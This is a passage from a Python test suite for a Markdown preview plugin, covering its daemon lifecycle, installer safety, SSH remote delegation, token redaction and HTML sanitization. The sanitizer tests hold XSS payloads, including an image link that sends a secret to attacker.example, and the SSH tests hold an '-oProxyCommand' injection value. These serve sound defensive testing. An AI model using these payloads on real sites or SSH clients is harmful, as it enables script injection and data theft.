        self.assertTrue(sp1["was_running"])
        self.assertFalse(open_preview._pid_alive(r2["pid"]))
        self.assertFalse(self._run_cli("status")["running"])

        sp2 = self._run_cli("stop")
        self.assertTrue(sp2["stopped"])
        self.assertFalse(sp2["was_running"])

    def test_foreground_and_duplicate_direct_launch_preserve_managed_daemon(self):
        port1, token1, h1 = open_preview._ensure_server(idle_timeout=30)
        pid1 = h1["pid"]
        env = _clean_env(REX_MD_PREVIEW_STATE_DIR=str(self.state_dir))

        fg = subprocess.Popen(
            [sys.executable, str(BIN_DIR / "server.py"), "--foreground", "--idle-timeout", "30"],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
        )
        try:
            ready, _, _ = select.select([fg.stdout], [], [], 5.0)
            self.assertTrue(ready, "foreground server did not emit URL before timeout")
            url_line = fg.stdout.readline().strip()
            self.assertTrue(url_line.startswith("http://127.0.0.1:"))
            self.assertNotEqual(int(urllib.parse.urlsplit(url_line).port), port1)
            st_during = open_preview._server_status()
            self.assertEqual((st_during["pid"], st_during["port"]), (pid1, port1))
        finally:
            if fg.poll() is None:
                fg.terminate()
                fg.wait(timeout=3.0)
            if fg.stdout:
                fg.stdout.close()
            if fg.stderr:
                fg.stderr.close()

        dup = subprocess.run(
            [sys.executable, str(BIN_DIR / "server.py"), "--state-dir", str(self.state_dir)],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
            timeout=5.0,
        )
        self.assertNotEqual(dup.returncode, 0)
        self.assertIn("already owns", dup.stderr.lower())
        self.assertIn(str(self.state_dir), dup.stderr)

        p_after, tok_after, _ = open_preview._read_server_state()
        self.assertEqual((p_after, tok_after), (port1, token1))
        self.assertEqual(open_preview._server_status()["pid"], pid1)

    def test_failed_termination_fails_stop_and_aborts_replacement(self):
        _, _, h1 = open_preview._ensure_server(idle_timeout=30)
        pid1 = h1["pid"]

        with mock.patch.object(open_preview, "_terminate_pid", return_value=(True, False)):
            res = open_preview._stop_server()
            self.assertFalse(res["stopped"])
            self.assertTrue(res["was_running"])
            self.assertEqual(res["pid"], pid1)

            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                rc = open_preview.main(["stop"])
            self.assertEqual(rc, 1)
            cli_out = json.loads(buf.getvalue())
            self.assertFalse(cli_out["stopped"])
            self.assertTrue(cli_out["was_running"])
            self.assertEqual(cli_out["pid"], pid1)

            launched = []
            real_run = subprocess.run

            def _spy_run(argv, *args, **kwargs):
                if "--daemon" in argv:
                    launched.append(argv)
                    raise AssertionError("must not launch replacement daemon")
                return real_run(argv, *args, **kwargs)

            with mock.patch.object(open_preview.subprocess, "run", side_effect=_spy_run):
                with self.assertRaises(RuntimeError):
                    open_preview._ensure_server(idle_timeout=30, force_restart=True)
            self.assertEqual(launched, [])

        self.assertTrue(open_preview._pid_alive(pid1))
        real_stop = open_preview._stop_server()
        self.assertTrue(real_stop["stopped"])
        self.assertTrue(real_stop["was_running"])

    def test_uninstall_does_not_signal_reused_unrelated_pid(self):
        sleeper = self._spawn_sleeper()
        self.state_dir.mkdir(parents=True, exist_ok=True)
        (self.state_dir / "server.json").write_text(
            json.dumps({"port": 1, "token": "stale-token-0123456789", "pid": sleeper.pid}),
            encoding="utf-8",
        )
        env = _clean_env(
            REX_MD_PREVIEW_STATE_DIR=str(self.state_dir),
            XDG_CONFIG_HOME=str(Path(self._td.name) / "xdg_config"),
        )
        res = subprocess.run(
            [str(REPO_DIR / "install.sh"), "--uninstall"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env,
            timeout=10.0,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr)
        time.sleep(0.15)
        self.assertIsNone(sleeper.poll())
        self.assertFalse(self.state_dir.exists())

    def test_stale_port_never_receives_token_or_kills_unrelated_pid(self):
        sleeper = self._spawn_sleeper()
        received: List[str] = []

        class FakeHandler(BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                return

            def do_GET(self):
                received.append(self.path)
                body = json.dumps({"ok": True, "pid": sleeper.pid}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        with _http_server(FakeHandler) as (_, port):
            self.state_dir.mkdir(parents=True, exist_ok=True)
            (self.state_dir / "server.json").write_text(
                json.dumps({"port": port, "token": "saved-secret-token", "pid": None}),
                encoding="utf-8",
            )
            res = open_preview._stop_server()
            self.assertTrue(res["stopped"])
            self.assertFalse(res["was_running"])
            self.assertEqual(received, [])
            self.assertIsNone(sleeper.poll())

        with self.subTest(case="spoofed_health_pid"):
            was_running, stopped, pid = open_preview._stop_running_unlocked(
                {"pid": None}, {"ok": True, "pid": sleeper.pid}
            )
            self.assertEqual((was_running, stopped, pid), (False, True, None))
            self.assertIsNone(sleeper.poll())

    def test_each_override_change_restarts_independently(self):
        default_pandoc = open_preview._resolve_pandoc_path(None)
        want_hash = open_preview._script_hash(open_preview.SERVER_SCRIPT)
        base_health = {
            "ok": True,
            "pid": 12345,
            "script_hash": want_hash,
            "idle_timeout": 3600.0,
            "lang": "en",
            "pandoc": default_pandoc,
        }
        cases = [
            ("unchanged", dict(base_health), False),
            ("lang_changed", dict(base_health, lang="zh-CN"), True),
            ("idle_changed", dict(base_health, idle_timeout=60.0), True),
            ("pandoc_changed", dict(base_health, pandoc="/tmp/other-pandoc"), True),
        ]
        for label, health, should_restart in cases:
            with self.subTest(case=label):
                with mock.patch.object(open_preview, "_read_server_state", return_value=(49999, "tok", {"pid": 12345})), \
                        mock.patch.object(open_preview, "_verified_health", return_value=health), \
                        mock.patch.object(open_preview, "_stop_running_unlocked", return_value=(True, True, 12345)) as m_stop, \
                        mock.patch.object(
                            open_preview.subprocess,
                            "run",
                            return_value=subprocess.CompletedProcess([], 1, stdout="", stderr="stopped-for-test"),
                        ) as m_run:
                    if should_restart:
                        with self.assertRaisesRegex(RuntimeError, "stopped-for-test"):
                            open_preview._ensure_server()
                        m_stop.assert_called_once()
                        cmd = m_run.call_args[0][0]
                        self.assertEqual(cmd[cmd.index("--idle-timeout") + 1], "3600.0")
                        self.assertEqual(cmd[cmd.index("--lang") + 1], "en")
                        self.assertNotIn("PANDOC_PATH", m_run.call_args[1]["env"])
                    else:
                        port, tok, got = open_preview._ensure_server()
                        self.assertEqual((port, tok, got["pid"]), (49999, "tok", 12345))
                        m_stop.assert_not_called()
                        m_run.assert_not_called()

    def test_install_sh_roundtrip_and_safety(self):
        td = Path(self._td.name)
        repo_copy = td / "repo-copy"
        (repo_copy / "bin").mkdir(parents=True)
        shutil.copy2(REPO_DIR / "install.sh", repo_copy / "install.sh")
        shutil.copy2(REPO_DIR / "bin" / "open_preview.py", repo_copy / "bin" / "open_preview.py")
        shutil.copy2(REPO_DIR / "bin" / "server.py", repo_copy / "bin" / "server.py")
        (repo_copy / "install.sh").chmod(0o755)
        installer = str(repo_copy / "install.sh")

        fake_xdg = td / "xdg_config"
        plugins_dir = fake_xdg / "rex" / "plugins"
        target_link = plugins_dir / "rex-md-preview"
        env = _clean_env(REX_MD_PREVIEW_STATE_DIR=str(self.state_dir), XDG_CONFIG_HOME=str(fake_xdg))

        def run_sh(*args):
            return subprocess.run([installer, *args], stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, env=env, timeout=10.0)

        # Reject typos and extra arguments.
        self.assertEqual(run_sh("--uninstal").returncode, 2)
        self.assertFalse(target_link.exists())
        self.assertEqual(run_sh("--uninstall", "extra").returncode, 2)

        # Clean install + idempotent reinstall + uninstall round-trip.
        self.assertEqual(run_sh().returncode, 0)
        self.assertTrue(target_link.is_symlink())
        self.assertEqual(os.path.realpath(target_link), os.path.realpath(repo_copy))
        self.assertEqual(run_sh().returncode, 0)
        self.assertEqual(run_sh("--uninstall").returncode, 0)
        self.assertFalse(target_link.exists())

        # Both install and uninstall preserve unrelated symlinks and sentinel state files.
        self.state_dir.mkdir(parents=True, exist_ok=True)
        sentinel = self.state_dir / "keep-me.txt"
        sentinel.write_text("important", encoding="utf-8")
        (self.state_dir / "server.log").write_text("log", encoding="utf-8")
        other_dir = td / "other-plugin"
        other_dir.mkdir()
        target_link.symlink_to(other_dir)

        self.assertNotEqual(run_sh().returncode, 0)
        self.assertEqual(os.readlink(target_link), str(other_dir))
        self.assertEqual(run_sh("--uninstall").returncode, 0)
        self.assertTrue(sentinel.is_file())
        self.assertFalse((self.state_dir / "server.log").exists())
        self.assertEqual(os.readlink(target_link), str(other_dir))

        # Install refuses to overwrite or nest inside a non-symlink directory.
        target_link.unlink()
        target_link.mkdir()
        self.assertNotEqual(run_sh().returncode, 0)
        self.assertFalse((target_link / "rex-md-preview").exists())

    def test_pandoc_path_switch_restore_and_invalid_path(self):
        real_pandoc = server._find_pandoc()
        td = Path(self._td.name)
        wrapper_a = td / "pandoc-a"
        wrapper_b = td / "pandoc-b"
        for wp in (wrapper_a, wrapper_b):
            wp.write_text(f'#!/bin/sh\nexec "{real_pandoc}" "$@"\n', encoding="utf-8")
            wp.chmod(0o755)

        port1, token1, h1 = open_preview._ensure_server(pandoc_path=str(wrapper_a), idle_timeout=30)
        self.assertEqual(h1["pandoc"], os.path.realpath(str(wrapper_a)))

        # Switching A -> B replaces daemon and preserves port/token.
        port2, token2, h2 = open_preview._ensure_server(pandoc_path=str(wrapper_b), idle_timeout=30)
        self.assertEqual((port2, token2), (port1, token1))
        self.assertNotEqual(h2["pid"], h1["pid"])
        self.assertEqual(h2["pandoc"], os.path.realpath(str(wrapper_b)))
        self.assertFalse(open_preview._pid_alive(h1["pid"]))

        # Invalid explicit path fails fast twice WITHOUT stopping or replacing running daemon.
        bad_path = str(td / "no-such-pandoc")
        for _ in range(2):
            with self.assertRaises(RuntimeError):
                open_preview._ensure_server(pandoc_path=bad_path, idle_timeout=30)
        self.assertEqual(open_preview._server_status()["pid"], h2["pid"])

        # Removing override restores default pandoc path.
        port3, token3, h3 = open_preview._ensure_server(idle_timeout=30)
        self.assertEqual((port3, token3), (port1, token1))
        self.assertNotEqual(h3["pid"], h2["pid"])
        self.assertEqual(h3["pandoc"], real_pandoc)


class TestRexOpenDispatch(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.tmp = Path(self._td.name)

    def _make_exec(self, name: str, body: str = "#!/bin/sh\nexit 0\n") -> Path:
        p = self.tmp / name
        p.write_text(body, encoding="utf-8")
        p.chmod(0o755)
        return p

    def test_resolve_rex_bin_configured_and_errors(self):
        good = self._make_exec("rex")
        self.assertEqual(open_preview._resolve_rex_bin(configured=str(good)), str(good))

        non_exec = self.tmp / "not-exec"
        non_exec.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        non_exec.chmod(0o644)
        for bad in (non_exec, self.tmp / "missing-rex"):
            with self.subTest(bad=bad.name):
                with self.assertRaises(RuntimeError):
                    open_preview._resolve_rex_bin(configured=str(bad))

    def test_resolve_rex_bin_path_ps_fallback_and_missing(self):
        bin_dir = self.tmp / "bin with space"
        bin_dir.mkdir()
        path_rex = bin_dir / "rex"
        path_rex.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        path_rex.chmod(0o755)
        with mock.patch.dict(os.environ, {"PATH": str(bin_dir)}):
            self.assertEqual(open_preview._resolve_rex_bin(), str(path_rex))

        other_bin = self._make_exec("python3")
        with mock.patch.object(open_preview.shutil, "which", return_value=None), \
                mock.patch.object(open_preview, "HOME", self.tmp / "empty-home"):
            # Valid ps result matching basename "rex" succeeds.
            with mock.patch.object(
                open_preview.subprocess,
                "run",
                return_value=subprocess.CompletedProcess([], 0, stdout=f"{path_rex}\n", stderr=""),
            ):
                self.assertEqual(open_preview._resolve_rex_bin(server_pid=12345), str(path_rex))

            for label, pid, ps_stdout in (
                ("wrong_name", 12345, f"{other_bin}\n"),
                ("empty_ps", 12345, ""),
                ("no_pid", None, ""),
            ):
                with self.subTest(case=label):
                    with mock.patch.object(
                        open_preview.subprocess,
                        "run",
                        return_value=subprocess.CompletedProcess([], 0, stdout=ps_stdout, stderr=""),
                    ):
                        with self.assertRaises(RuntimeError):
                            open_preview._resolve_rex_bin(server_pid=pid)

    def test_open_url_via_rex_env_args_redaction_and_timeout(self):
        fake_rex = self._make_exec("rex")
        tok = "secret+tok/123"
        quoted_tok = urllib.parse.quote(tok)
        url = f"http://127.0.0.1:49626/view?token={quoted_tok}&agent=agy"

        with mock.patch.object(
            open_preview.subprocess,
            "run",
            return_value=subprocess.CompletedProcess([], 0, stdout="", stderr=""),
        ) as m_run:
            used = open_preview._open_url_via_rex(
                url, "client:abc", rex_server="unix:///tmp/rex.sock", rex_bin=str(fake_rex), token=tok
            )
        self.assertEqual(used, str(fake_rex))
        self.assertEqual(
            m_run.call_args[0][0],
            [str(fake_rex), "open", "--autostart=false", "-C", "client:abc", url],
        )
        self.assertEqual(m_run.call_args[1]["env"]["REX_SERVER"], "unix:///tmp/rex.sock")

        with mock.patch.object(
            open_preview.subprocess,
            "run",
            return_value=subprocess.CompletedProcess([], 3, stdout="", stderr=f"failed url={url} raw={tok}"),
        ):
            with self.assertRaises(RuntimeError) as ctx:
                open_preview._open_url_via_rex(url, "client:abc", rex_bin=str(fake_rex), token=tok)
        msg = str(ctx.exception)
        self.assertNotIn(tok, msg)
        self.assertNotIn(quoted_tok, msg)
        self.assertIn("<redacted>", msg)

        with mock.patch.object(
            open_preview.subprocess,
            "run",
            side_effect=subprocess.TimeoutExpired(cmd=[str(fake_rex)], timeout=10.0),
        ):
            with self.assertRaisesRegex(RuntimeError, "timed out"):
                open_preview._open_url_via_rex(url, "client:abc", rex_bin=str(fake_rex), token=tok)

    def test_main_dispatches_index_pane_auto_fallback_and_dry_run(self):
        sess_file = _write_jsonl(self.tmp / "projects" / "demo" / "confirmed.jsonl", [])
        stale_sid = "11111111-1111-1111-1111-111111111111"
        confirmed_sid = "22222222-2222-2222-2222-222222222222"

        # R6 regression: PID fallback returning a new session must pair (p_sid, p_path).
        with mock.patch.object(open_preview, "_transcript_path_for", return_value=None), \
                mock.patch.object(open_preview, "_resolve_claude_from_pid", return_value=(confirmed_sid, str(sess_file))):
            agent, sid, target = open_preview._resolve_block_target({
                "process": {"pid": 777, "name": "claude"},
                "resume_records": [{
                    "chosen": True,
                    "owner": {"pid": 777},
                    "program": "claude",
                    "command": ["claude", "--resume", stale_sid],
                }],
            })
        self.assertEqual((agent, sid, target), ("claude", confirmed_sid, str(sess_file)))

        cases = [
            ("index", {"mode": "index", "return_url": True, "open_client_id": "client:a"}, "index", "/sessions", None, True),
            ("pane_view_auto", {"mode": "pane", "return_url": True, "open_client_id": "client:a", "process": {"pid": 777, "name": "claude"}}, "view", "/view", "auto", True),
            ("pane_fallback", {"mode": "pane", "return_url": True, "open_client_id": "client:a", "process": {"name": "zsh"}}, "index_fallback", "/sessions", None, True),
            ("dry_run", {"mode": "index", "dry_run": True, "open_client_id": "client:a"}, "index", "/sessions", None, False),
        ]
        for label, payload, exp_mode, exp_path, exp_view, exp_opened in cases:
            with self.subTest(case=label):
                buf = io.StringIO()
                pid_mock = (confirmed_sid, str(sess_file)) if label == "pane_view_auto" else (None, None)
                with mock.patch.object(open_preview, "_ensure_server", return_value=(49626, "tok123", {})), \
                        mock.patch.object(open_preview, "_resolve_claude_from_pid", return_value=pid_mock), \
                        mock.patch.object(open_preview, "_open_url_via_rex", return_value="/custom/rex") as m_open, \
                        contextlib.redirect_stdout(buf):
                    rc = open_preview.main([json.dumps(payload)])
                self.assertEqual(rc, 0)
                out = json.loads(buf.getvalue())
                self.assertEqual(out["mode"], exp_mode)
                parsed = urllib.parse.urlsplit(out["url"])
                self.assertEqual(parsed.path, exp_path)
                qs = urllib.parse.parse_qs(parsed.query)
                self.assertEqual(qs["token"], ["tok123"])
                if exp_view:
                    self.assertEqual(qs["view"], [exp_view])
                    self.assertEqual(out["sid"], confirmed_sid)
                if exp_opened:
                    self.assertEqual(out["opened_via"], "rex_open")
                    m_open.assert_called_once()
                else:
                    self.assertNotIn("opened_via", out)
                    m_open.assert_not_called()


class TestRemoteDelegation(unittest.TestCase):
    def _fake_api(self, client_info: Dict[str, Any]):
        def _handler(exe, method, params=None):
            if method == "hosts.list":
                return {
                    "hosts": [{
                        "id": "host:1",
                        "label": "server-b",
                        "endpoints": ["ssh://alice@192.0.2.10:2202"],
                    }]
                }
            if method == "client.inspect":
                return {"client": {"info": client_info}}
            raise AssertionError(f"unexpected method: {method}")

        return _handler

    def test_parse_ssh_endpoint_validation(self):
        for ep, expected in (
            ("ssh://alice@192.0.2.10", ("alice@192.0.2.10", None)),
            ("ssh://alice@box.local:2222", ("alice@box.local", 2222)),
        ):
            with self.subTest(valid=ep):
                self.assertEqual(open_preview._parse_ssh_endpoint(ep), expected)
        for bad in (
            "https://example.com",
            "ssh://-oProxyCommand=bad@host",
            "ssh://user@-host",
            "ssh://",
            "ssh://alice@host:0",
            "ssh://alice@host:abc",
            "ssh://alice@host:99999",
        ):
            with self.subTest(invalid=bad):
                with self.assertRaises(RuntimeError):
                    open_preview._parse_ssh_endpoint(bad)

    def test_delegate_remote_preview_and_stdin_mode(self):
        payload = {
            "mode": "pane",
            "remote_server": "server-b",
            "local_client_id": "client:local-1",
            "pandoc": "/local/only/pandoc",
            "rex_bin": "/local/rex",
            "title": "hello",
        }
        api = self._fake_api({"kind": "app", "platform": "macos", "label": "client-a"})
        ok_resp = subprocess.CompletedProcess(
            [], 0,
            stdout=json.dumps({"mode": "view", "url": "http://127.0.0.1:49626/view?token=abc", "opened_via": "rex_open"}),
            stderr="",
        )
        buf = io.StringIO()
        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=api), \
                mock.patch.object(open_preview.shutil, "which", return_value="/usr/bin/ssh"), \
                mock.patch.object(open_preview.subprocess, "run", return_value=ok_resp) as m_run, \
                mock.patch.object(open_preview, "_ensure_server") as m_ensure, \
                mock.patch.object(sys, "stdin", io.StringIO(json.dumps(payload))), \
                contextlib.redirect_stdout(buf):
            rc = open_preview.main(["-"])

        self.assertEqual(rc, 0)
        m_ensure.assert_not_called()
        out = json.loads(buf.getvalue())
        self.assertEqual((out["opened_via"], out["remote_server"]), ("rex_open", "server-b"))
        argv = m_run.call_args[0][0]
        self.assertIn("-p", argv)
        self.assertIn("2202", argv)
        self.assertIn("alice@192.0.2.10", argv)
        sent = json.loads(m_run.call_args[1]["input"])
        self.assertEqual(sent["open_client_id"], "client-a")
        self.assertTrue(sent["return_url"])
        for stripped in ("pandoc", "remote_server", "local_client_id", "rex_bin"):
            self.assertNotIn(stripped, sent)

        # Invalid JSON and timeout from remote SSH produce RuntimeError.
        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=api), \
                mock.patch.object(open_preview.shutil, "which", return_value="/usr/bin/ssh"):
            with mock.patch.object(open_preview.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout="{bad", stderr="")):
                with self.assertRaisesRegex(RuntimeError, "invalid JSON"):
                    open_preview._delegate_remote_preview(payload, "server-b", dry_run=False)
            with mock.patch.object(open_preview.subprocess, "run", side_effect=subprocess.TimeoutExpired(cmd=["ssh"], timeout=20.0)):
                with self.assertRaisesRegex(RuntimeError, "timed out"):
                    open_preview._delegate_remote_preview(payload, "server-b", dry_run=False)

    def test_delegate_remote_rejects_unsupported_clients(self):
        cases = [
            ("desktop_no_label", {"kind": "app", "platform": "macos"}, "Label"),
            ("ios_app", {"kind": "app", "platform": "ios", "label": "iphone"}, "desktop Rex app clients only"),
            ("cli_client", {"kind": "cli", "platform": "macos"}, "desktop Rex app clients only"),
        ]
        for label, info, expected_msg in cases:
            with self.subTest(case=label):
                with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                        mock.patch.object(open_preview, "_local_rex_json", side_effect=self._fake_api(info)), \
                        mock.patch.object(open_preview.subprocess, "run") as m_ssh:
                    with self.assertRaisesRegex(RuntimeError, expected_msg):
                        open_preview._delegate_remote_preview(
                            {"mode": "index", "local_client_id": "client:1"}, "server-b", dry_run=False
                        )
                    m_ssh.assert_not_called()

    def test_delegate_remote_ssh_failure_redacts_token(self):
        api = self._fake_api({"kind": "app", "platform": "macos", "label": "client-a"})
        fail = subprocess.CompletedProcess(
            [], 1, stdout="", stderr="failed: http://127.0.0.1:49626/view?token=supersecret&agent=agy"
        )
        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=api), \
                mock.patch.object(open_preview.shutil, "which", return_value="/usr/bin/ssh"), \
                mock.patch.object(open_preview.subprocess, "run", return_value=fail):
            with self.assertRaises(RuntimeError) as ctx:
                open_preview._delegate_remote_preview(
                    {"mode": "index", "local_client_id": "client:1"}, "server-b", dry_run=False
                )
        msg = str(ctx.exception)
        self.assertIn("server-b", msg)
        self.assertNotIn("supersecret", msg)
        self.assertIn("token=<redacted>", msg)


class TestHtmlSanitization(unittest.TestCase):
    def test_render_markdown_neutralizes_xss_and_preserves_safe_features(self):
        dangerous = (
            "<script>alert(1)</script>\n\n"
            '<div class="sheet-backdrop open" id="service-sheet">fake</div>\n\n'
            '</div></section><a href="https://evil.example" class="btn">Refresh</a>\n\n'
            "<img src=x onerror=alert(1)>\n\n"
            "![leak](https://attacker.example/leak?q=SECRET)\n\n"
            "[bad1](javascript:alert(1)) [bad2](&#106;avascript:alert(1)) "
            "[bad3](data:text/html,<script>alert(1)</script>) "
            "[good](https://example.com) [mail](mailto:hi@example.com)\n\n"
            "$x^2 + y^2$\n\n"
            "| a | b |\n| :--- | ---: |\n| 1 | 2 |\n"
        )
        rendered = server._render_markdown(dangerous)
        dom = _DomInspector()
        dom.feed(rendered)
        tag_names = {t for t, _ in dom.tags}
        self.assertNotIn("script", tag_names)
        self.assertNotIn("div", tag_names)
        self.assertNotIn("img", tag_names)
        self.assertIn("math", tag_names)
        self.assertIn("table", tag_names)
        for _, attrs in dom.tags:
            for k in attrs:
                self.assertFalse(k.startswith("on"), f"unexpected event handler {k}")
        links = {attrs.get("href"): attrs for t, attrs in dom.tags if t == "a" and attrs.get("href")}
        self.assertIn("https://example.com", links)
        self.assertEqual(links["https://example.com"].get("rel"), "noopener noreferrer")
        self.assertIn("mailto:hi@example.com", links)
        for href in links:
            self.assertFalse(href.lower().startswith(("javascript:", "data:")))
        visible = "".join(dom.visible_text)
        self.assertIn("<script>alert(1)</script>", visible)
        self.assertIn("[Image: leak]", visible)
        th_styles = [attrs.get("style") or "" for t, attrs in dom.tags if t == "th"]
        self.assertTrue(any("left" in s for s in th_styles))
        self.assertTrue(any("right" in s for s in th_styles))

    def test_sanitize_html_behavior_table(self):
        # Structural balancing and stray closers remain exact.
        self.assertEqual(server._sanitize_html("<div><p>unclosed"), "<div><p>unclosed</p></div>")
        self.assertEqual(server._sanitize_html("</div><span>ok</span>"), "&lt;/div&gt;<span>ok</span>")

        # Attribute filtering and controls checked semantically.
        dom = _DomInspector()
        dom.feed(server._sanitize_html('<p id="btn-service" class="btn sourceCode" style="background:url(javascript:alert(1))" onclick="evil()">hi</p>'))
        p_tag = next(attrs for t, attrs in dom.tags if t == "p")
        self.assertEqual(p_tag.get("class"), "sourceCode")
        self.assertNotIn("id", p_tag)
        self.assertNotIn("style", p_tag)
        self.assertNotIn("onclick", p_tag)
        self.assertEqual("".join(dom.visible_text), "hi")

        txt_dom = _DomInspector()
        txt_dom.feed(server._sanitize_html('<input type="text" value="x">'))
        self.assertNotIn("input", {t for t, _ in txt_dom.tags})
        self.assertIn("<input", "".join(txt_dom.visible_text))

        cb_dom = _DomInspector()
        cb_dom.feed(server._sanitize_html('<input type="checkbox" checked="">'))
        cb_attrs = next(attrs for t, attrs in cb_dom.tags if t == "input")
        self.assertEqual(cb_attrs.get("type"), "checkbox")
        self.assertIn("checked", cb_attrs)
        self.assertIn("disabled", cb_attrs)


class TestClientJsBehavior(unittest.TestCase):
    def test_live_poll_js_serial_retry_visibility_and_banner(self):
        harness = _NODE_DOM_PREAMBLE + r"""
const js = fs.readFileSync(process.argv[2], 'utf8');
let nextTimerId = 1;
const pendingTimers = new Map();
const timers = {
  setTimeout: (fn, delay) => { const id = nextTimerId++; pendingTimers.set(id, { fn, delay }); return id; },
  clearTimeout: (id) => { pendingTimers.delete(id); },
};
const fireAllTimers = async () => {
  const entries = Array.from(pendingTimers.entries());
  pendingTimers.clear();
  for (const [, entry] of entries) await entry.fn();
  await flushMicrotasks();
};

const banner = mkEl('div');
const procBtn = mkEl('button');
const docListeners = {};
const reqs = [];
const { ctx, doc } = makePageEnv({
  els: { 'update-banner': banner, 'btn-process': procBtn },
  meta: { stateUrl: '/api/state?token=t', textSig: 't1', fullSig: 'f1' },
  docListeners,
  timers,
  fetchImpl: () => { const d = defer(); reqs.push(d); return d.promise; },
});
vm.runInNewContext(js, ctx);
(async () => {
  if (pendingTimers.size !== 1) throw new Error('expected 1 initial poll timer');
  // 1) Slow in-flight request prevents overlapping poll even on visibilitychange.
  await fireAllTimers();
  if (reqs.length !== 1) throw new Error('expected 1 fetch');
  doc.hidden = false;
  for (const fn of (docListeners.visibilitychange || [])) fn();
  if (pendingTimers.size !== 0) throw new Error('must not schedule while request in flight');

  // Process-only change keeps banner hidden until process mode is toggled on.
  reqs[0].resolve({ ok: true, json: async () => ({ textSig: 't1', fullSig: 'f2' }) });
  await flushMicrotasks();
  if (banner.classList.contains('show')) throw new Error('process-only change must not show banner');
  if (pendingTimers.size !== 1) throw new Error('expected exactly 1 retry timer after success');
  await procBtn.dispatch('click');
  if (!banner.classList.contains('show')) throw new Error('banner must appear when process mode enabled');

  // 2) Failed request schedules retry once.
  await fireAllTimers();
  if (reqs.length !== 2) throw new Error('expected 2nd fetch');
  reqs[1].reject(new Error('network down'));
  await flushMicrotasks();
  if (pendingTimers.size !== 1) throw new Error('expected retry timer after failure');

  // 3) Hidden tab pauses polling; returning visible schedules once.
  doc.hidden = true;
  await fireAllTimers();
  if (reqs.length !== 2 || pendingTimers.size !== 0) throw new Error('hidden tab must pause polling');
  doc.hidden = false;
  for (const fn of (docListeners.visibilitychange || [])) fn();
  if (pendingTimers.size !== 1) throw new Error('visible tab must schedule exactly 1 timer');
})().catch((e) => { console.error(e); process.exit(1); });
"""
        _run_node(self, harness, extra_js=server.PAGE_JS)

    def test_local_storage_prefs_js_and_reload(self):
        harness = _NODE_DOM_PREAMBLE + r"""
const js = fs.readFileSync(process.argv[2], 'utf8');
const store = {};
const build = (storageThrows = false) => {
  const procBtn = mkEl('button');
  const openBtn = mkEl('button');
  const tmplStd = mkEl('button', { 'data-tmpl': 'standard' }); tmplStd.textContent = 'Standard';
  const tmplClean = mkEl('button', { 'data-tmpl': 'clean' }); tmplClean.textContent = 'Clean';
  const scopeOne = mkEl('button', { 'data-scope': 'one' });
  const scopeAll = mkEl('button', { 'data-scope': 'all' });
  const mdSheet = mkEl('div');
  mdSheet.querySelectorAll = (sel) => sel === '[data-tmpl]' ? [tmplStd, tmplClean] : (sel === '[data-scope]' ? [scopeOne, scopeAll] : []);
  mdSheet.querySelector = (sel) => sel.includes('clean') ? tmplClean : tmplStd;
  const viewAllLink = mkEl('a', { 'data-view': 'all' });
  const optThinking = mkEl('input'); optThinking.checked = true;
  const optTools = mkEl('input'); optTools.checked = true;
  const optRedact = mkEl('input'); optRedact.checked = false;
  const fetchUrls = [];
  const els = {
    'btn-process': procBtn,
    'md-sheet': mdSheet,
    'btn-copy-md': openBtn,
    'md-preview': mkEl('pre'),
    'md-stats': mkEl('span'),
    'tmpl-desc': mkEl('p'),
    'btn-md-copy-now': mkEl('button'),
    'btn-md-download': mkEl('a'),
    'opt-thinking': optThinking,
    'opt-tools': optTools,
    'opt-redact': optRedact,
    'secret-badge': mkEl('span'),
    'opt-row-proc': mkEl('span'),
    'toast': mkEl('div'),
  };
  const env = makePageEnv({
    els,
    meta: { exportBaseUrl: '/api/export.md?token=t', viewMode: 'one', curTurn: 2 },
    store,
    storageThrows,
    viewLinks: [viewAllLink],
    fetchImpl: async (u) => {
      fetchUrls.push(u);
      return { ok: true, json: async () => ({ markdown: 'MD', lines: 1, chars: 2, approx_tokens: 1, secrets_found: 0, redacted: false }) };
    },
  });
  vm.runInNewContext(js, env.ctx);
  return { procBtn, viewAllLink, openBtn, tmplStd, tmplClean, scopeOne, scopeAll, optThinking, optTools, optRedact, fetchUrls, bodyCls: env.bodyCls };
};

(async () => {
  const p1 = build(false);
  await p1.procBtn.dispatch('click');
  await p1.viewAllLink.dispatch('click');
  if (store.rex_md_preview_process !== '1' || store.rex_md_preview_view !== 'all') {
    throw new Error('process/view prefs not persisted');
  }
  await p1.openBtn.dispatch('click');
  await p1.scopeAll.dispatch('click');
  p1.optRedact.checked = true;
  await p1.optRedact.dispatch('change');
  // Keep thinking/tools ON before switching to Clean so defaults MUST flip both OFF.
  p1.optThinking.checked = true;
  p1.optTools.checked = true;
  await p1.tmplClean.dispatch('click');
  if (p1.optThinking.checked || p1.optTools.checked) {
    throw new Error('switching to clean must reset thinking/tools to false');
  }
  if (store.rex_md_preview_template !== 'clean' || store.rex_md_preview_export_thinking !== '0' || store.rex_md_preview_export_tools !== '0') {
    throw new Error('template defaults not saved');
  }

  // Reload into a brand-new VM sharing only localStorage.
  const p2 = build(false);
  if (!p2.bodyCls.has('show-process')) throw new Error('process mode not restored on fresh VM');
  await p2.openBtn.dispatch('click');
  await flushMicrotasks();
